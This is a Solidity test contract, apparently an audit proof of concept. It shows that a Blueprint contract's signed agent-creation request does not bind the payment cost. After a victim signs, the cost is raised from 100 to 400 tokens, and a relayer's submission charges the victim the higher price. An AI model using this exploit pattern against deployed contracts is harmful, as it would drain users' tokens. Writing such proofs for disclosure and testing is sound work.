// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9109_L01_r1 is ExhibitHarness {
    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _fundVictim(address victim) private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _sign(uint256 pk, bytes32 pid, string memory proposal, string memory url)
        private
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_admin_action", 1);
        _impact("cond_front_run", 1);

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address relayer = address(0xBEEF);

        _victim(victim);
        _attacker(relayer);
        _protocol(address(blueprint));

        _setupPayment();
        _fundVictim(victim);

        bytes32 pid = keccak256("project-l01");
        string memory proposal = "base64Proposal";
        string memory url = "app.crestal.network";

        // Victim signs off-chain while cost is 100e18.
        bytes memory sig = _sign(pk, pid, proposal, url);

        // Cost is raised after the signature was produced.
        blueprint.setCreateAgentTokenCost(address(mockToken), 400e18);

        uint256 beforeBal = mockToken.balanceOf(victim);

        // Relayer submits the victim-signed payload; signature does not bind the cost.
        vm.prank(relayer);
        blueprint.createAgentWithTokenWithSig(pid, proposal, address(0), url, address(mockToken), sig);

        uint256 afterBal = mockToken.balanceOf(victim);
        assertEq(beforeBal - afterBal, 400e18, "victim charged post-signature price");
    }
}
